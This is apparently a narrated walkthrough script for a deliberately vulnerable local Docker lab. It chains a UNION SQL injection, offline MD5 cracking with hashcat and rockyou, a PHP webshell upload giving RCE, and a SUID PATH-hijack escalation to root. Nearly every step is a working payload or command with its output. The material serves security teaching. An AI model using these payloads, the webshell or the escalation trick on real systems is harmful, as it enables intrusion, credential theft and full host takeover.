# ATTACK_FLOW.md — One Continuous Chain (screen-recording script)

**Target:** `http://localhost:8088` (intentionally vulnerable lab — isolated host only)
**Two windows on screen:** a **browser** (left) and a **terminal** (right).

This is **one chain**: each step unlocks the next and the chain ends at **root**.

```
  SQL injection            Offline crack            Admin login → upload           Local privesc
  (dump admin hash)   →    (hashcat + rockyou)  →   (webshell → RCE as www-data) → (SUID → root)
     STEP 1                   STEP 2                     STEP 3                       STEP 4
```

Every command below was run against the live lab; the quoted output is real.

> ⚠️ Deliberately insecure. Run only inside the Docker lab on a machine you control.

---

## 0. Bring the lab up (pre-recording)

```bash
docker compose up -d --build     # web (php:apache) + db (mysql)
# wait ~20s for MySQL to finish initialising
```

Open `http://localhost:8088`. You are an outside attacker: you do **not** know any
password. The only accounts that exist are seeded as:

| Username | Password    | Role  | (attacker does not know these) |
|----------|-------------|-------|--------------------------------|
| admin    | `trustno1`  | admin | ← the chain recovers this      |
| alice    | `password123` | user | low-privilege user            |

---

# STEP 1 — SQL injection: steal the admin password hash

**Module:** `/vuln-sqli/search.php` (the catalogue search concatenates your input
straight into its SQL query).

### On screen (browser)
Go to **Search**, and in the search box type this UNION payload:

```
zzz' UNION SELECT id,CONCAT(username,0x3a,password),role FROM users WHERE username='admin'-- -
```

### Terminal equivalent
```bash
curl -s -G "http://localhost:8088/vuln-sqli/search.php" \
  --data-urlencode "q=zzz' UNION SELECT id,CONCAT(username,0x3a,password),role FROM users WHERE username='admin'-- -" \
  | grep -oE "admin:[0-9a-f]{32}"
```

**Output (real):**
> ```
> admin:5fcfd41e547a12215b173ff47fdd3739
> ```

**Why it works:** the search builds `... WHERE title LIKE '%<your text>%'`. `zzz'`
closes the string, the `UNION SELECT` bolts on a second query that returns three
columns we control, and `-- -` comments out the rest. The admin’s **unsalted MD5**
password hash comes back dressed up as a search result.

Save the hash to a file for the next step:
```bash
echo '5fcfd41e547a12215b173ff47fdd3739' > hash.txt
```

---

# STEP 2 — Offline cracking: turn the hash into a password

The hash is **unsalted MD5** — fast to crack — and the admin reused a password that
is in the classic `rockyou.txt` wordlist (word #1001). So an offline dictionary
attack recovers the plaintext in seconds.

### Command (hashcat, mode 0 = MD5)
```bash
hashcat -m 0 -a 0 hash.txt rockyou.txt
hashcat -m 0 --show hash.txt
```

**Output (real):**
> ```
> Status...........: Cracked
> Hash.Mode........: 0 (MD5)
> Hash.Target......: 5fcfd41e547a12215b173ff47fdd3739
> Recovered........: 1/1 (100.00%) Digests
> ...
> 5fcfd41e547a12215b173ff47fdd3739:trustno1
> ```

### Alternative (John the Ripper — jumbo build, e.g. Kali)
```bash
john --format=raw-md5 --wordlist=rockyou.txt hash.txt
john --show --format=raw-md5 hash.txt      # -> admin password: trustno1
```

**Result: the admin password is `trustno1`.**

> Reproducing the crack in a throwaway container (rockyou cached in a volume):
> ```bash
> docker run --rm -v crackcache:/data ubuntu:24.04 bash -c '
>   apt-get update -qq && apt-get install -y -qq hashcat pocl-opencl-icd curl ca-certificates
>   cd /data
>   [ -f rockyou.txt ] || curl -sL -o rockyou.txt \
>     https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
>   echo 5fcfd41e547a12215b173ff47fdd3739 > hash.txt
>   hashcat -m 0 -a 0 --force hash.txt rockyou.txt
>   hashcat -m 0 --show hash.txt'
> ```

---

# STEP 3 — Log in as admin → reach the upload → get a shell

The upload feature is **admin-only**. As an anonymous visitor or a normal user it is
closed; only after logging in as admin does it open. The cracked password is the key.

### 3a. Prove the gate is real (optional, for the recording)
A normal user cannot reach it:
```bash
# anonymous
curl -s -o /dev/null -w "anon  -> %{http_code} %{redirect_url}\n" \
  http://localhost:8088/vuln-upload/upload.php
# logged-in regular user 'alice'
curl -s -c alice.jar -o /dev/null http://localhost:8088/login.php \
  --data-urlencode username=alice --data-urlencode password=password123
curl -s -b alice.jar -o /dev/null -w "alice -> %{http_code} %{redirect_url}\n" \
  http://localhost:8088/vuln-upload/upload.php
```
**Output (real):**
> ```
> anon  -> 302 http://localhost:8088/login.php
> alice -> 302 http://localhost:8088/login.php
> ```

### 3b. Log in as admin with the cracked password (browser)
Go to **Sign in** (`/login.php`), enter `admin` / `trustno1`. You are now admin.

```bash
curl -s -c admin.jar -o /dev/null -w "login -> %{http_code} %{redirect_url}\n" \
  http://localhost:8088/login.php \
  --data-urlencode username=admin --data-urlencode password=trustno1
```
**Output (real):**
> ```
> login -> 302 http://localhost:8088/index.php
> ```

### 3c. Open the now-unlocked upload page
In the navbar open **Account → Manage media** (or go to `/vuln-upload/upload.php`).
As admin it returns **200** and shows the **Store media** upload form.

### 3d. Upload a PHP webshell
Create it:
```bash
printf '%s\n' '<?php system($_GET["cmd"]); ?>' > shell.php
```
Upload it through the form (or):
```bash
curl -s -b admin.jar http://localhost:8088/vuln-upload/upload.php -F "file=@shell.php" \
  | grep -oi uploaded
```

### 3e. Run commands (RCE) by opening the file
```bash
curl -s "http://localhost:8088/vuln-upload/uploads/shell.php?cmd=id"
```
**Output (real):**
> ```
> uid=33(www-data) gid=33(www-data) groups=33(www-data),999(sqlshare)
> ```

**Why it works:** the uploader only calls `basename()` on the client filename — no
type, extension, or content checks — and saves into a folder that executes PHP. The
“picture” is really a program, so opening it runs it. We now have command execution
as the web user `www-data`.

---

# STEP 4 — Local privilege escalation to root

A SUID-root helper, `/usr/local/bin/backup-helper`, calls `tar` **by name** (no
absolute path). We hijack `$PATH` so our own `tar` runs as root.

```bash
curl -s -G "http://localhost:8088/vuln-upload/uploads/shell.php" --data-urlencode \
'cmd=cd /tmp && printf "#!/bin/sh\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n" > tar && chmod +x tar && PATH=/tmp:$PATH /usr/local/bin/backup-helper && /tmp/rootbash -p -c "id; cat /root/flag.txt"'
```
**Output (real):**
> ```
> uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data),999(sqlshare)
> FLAG{root_access_achieved_in_lab}
> ```

**Why it works:** `backup-helper` does `setuid(0)` then `system("tar ...")`. After
`setuid(0)` the shell keeps root, and `system()` finds `tar` via `$PATH` — so our
fake `tar` runs as **root**. It makes a SUID copy of `bash`; `rootbash -p` then gives
a root shell. Reading `/root/flag.txt` (mode `600`, root-only) proves full control.

---

## The chain in one breath (for the narrator)

> "The search box leaks the admin’s password hash. I crack it offline with rockyou
> and get `trustno1`. That password logs me into the admin account, which unlocks an
> upload feature — I upload a PHP shell and run commands as the web user. Finally one
> careless SUID helper turns that web user into **root**. Four steps, each one opening
> the next door."

## Reset between takes
```bash
docker compose down -v && docker compose up -d --build   # fresh DB, clean shells
```

---
*A separate, non-chain issue (stored XSS → CSRF in the reviews/account pages) is
documented as a bonus finding in `REPORT.md`; it is not part of this chain.*
